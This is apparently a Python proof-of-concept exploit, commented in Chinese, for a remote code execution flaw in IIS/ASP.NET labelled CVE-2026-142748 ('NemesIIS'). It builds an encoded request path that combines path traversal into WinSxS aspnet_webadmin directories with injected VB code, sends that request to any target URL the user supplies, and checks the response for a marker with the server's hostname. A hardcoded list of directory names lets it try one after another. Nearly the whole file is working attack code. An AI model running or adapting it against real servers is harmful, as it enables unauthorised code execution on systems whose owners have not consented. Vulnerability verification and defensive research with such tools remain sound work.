#!/usr/bin/env python3
"""
NemesIIS (CVE-2026-142748) 标记 PoC - 改进版
基于 dinosn/CVE-2026-142748，输出 NEMESIIS-RCE:<hostname>
"""

import socket
import ssl
import uuid
import re
import sys
import argparse
from urllib.parse import urlsplit

LS = "%E2%80%A8"
LQ = "%E2%80%9C"
RQ = "%E2%80%9D"

_WRITE_MARK = (
    "Write(" + LQ + "NEMESIIS-R" + RQ + ")",
    "Write(" + LQ + "CE:" + RQ + ")",
)
_WRITE_HOST = ("Write(System.Environment.MachineName)",)

WINSXS_DIRS = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_a7c09bda03ee02b8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
)

def path_universal(winsxs_dir: str, nonce: str) -> str:
    body = (
        ":" + RQ + ",1)",
        "%23If%20P=0",
        "End%20Sub",
        "Shared%20Sub%20New",
        "Dim%20r=HttpContext.Current.Response",
    ) + tuple("r." + line for line in _WRITE_MARK + _WRITE_HOST) + (
        "r.Flush",
        "r.End",
        "End%20Sub",
        "Sub%20R(__ctrl)",
        "%23Const%20P=1",
        "%23EndIf",
    )
    return (
        "/(X(A))/" + LS.join(body + (f"'{nonce}",))
        + "/..." * 8 + "/Windows/WinSxS/" + winsxs_dir
        + "/default.aspx/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    )

def build_request(target: str, path: str) -> tuple:
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target must be an http(s) URL")
    tls = parts.scheme == "https"
    request = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {parts.netloc}\r\n"
        "User-Agent: nemesiis-cve-2026-142748-poc\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")
    return parts.hostname, parts.port or (443 if tls else 80), tls, request

def send(host: str, port: int, tls: bool, request: bytes, timeout: float, insecure: bool) -> bytes:
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if tls:
            ctx = ssl.create_default_context()
            if insecure:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(request)
        chunks = []
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        sock.close()

def dechunk(body: bytes) -> bytes:
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out

def attempt(target: str, winsxs: str, nonce: str, timeout: float, insecure: bool, verbose: bool) -> tuple:
    path = path_universal(winsxs, nonce)
    host, port, tls, request = build_request(target, path)
    if verbose:
        print(f"[*] {winsxs}")
    try:
        resp = send(host, port, tls, request, timeout, insecure)
    except OSError as e:
        return False, str(e), "ERROR"
    head, _, body = resp.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    if verbose:
        print(f"    {status}")
    m = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", body)
    if m:
        return True, m.group(1).decode("latin-1"), status
    parts = status.split(" ")
    return False, parts[1] if len(parts) > 1 and parts[1].isdigit() else None, status

def main():
    parser = argparse.ArgumentParser(description="NemesIIS CVE-2026-142748 Marker PoC")
    parser.add_argument("--target", required=True, help="目标 URL")
    parser.add_argument("--winsxs", action="append", help="指定目录名")
    parser.add_argument("--nonce", help="8位十六进制 nonce")
    parser.add_argument("--timeout", type=float, default=15.0)
    parser.add_argument("--insecure", action="store_true", help="跳过 TLS 验证")
    parser.add_argument("--dry-run", action="store_true", help="只打印请求不发送")
    parser.add_argument("--verbose", "-v", action="store_true")
    parser.add_argument("--list-dirs", action="store_true")
    args = parser.parse_args()

    if args.list_dirs:
        for d in WINSXS_DIRS:
            print(d)
        return

    if args.nonce is None:
        args.nonce = uuid.uuid4().hex[:8]
    elif not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        parser.error("--nonce must be 8 lowercase hex digits")

    dirs = args.winsxs if args.winsxs else WINSXS_DIRS
    print(f"[*] Target: {args.target}")
    print(f"[*] Nonce: {args.nonce}")
    print(f"[*] Directories: {len(dirs)}")
    print()

    for winsxs in dirs:
        if args.dry_run:
            path = path_universal(winsxs, args.nonce)
            print(f"GET {path}")
            continue
        success, output, status = attempt(args.target, winsxs, args.nonce, args.timeout, args.insecure, args.verbose)
        if success:
            print(f"[+] VULNERABLE: {winsxs}")
            print(f"    Marker: NEMESIIS-RCE:{output}")
            print(f"    Status: {status}")
            return 0
        elif args.verbose:
            print(f"[-] {winsxs}: {status}")

    print("[!] Not vulnerable or all directories exhausted")
    return 1

if __name__ == "__main__":
    sys.exit(main())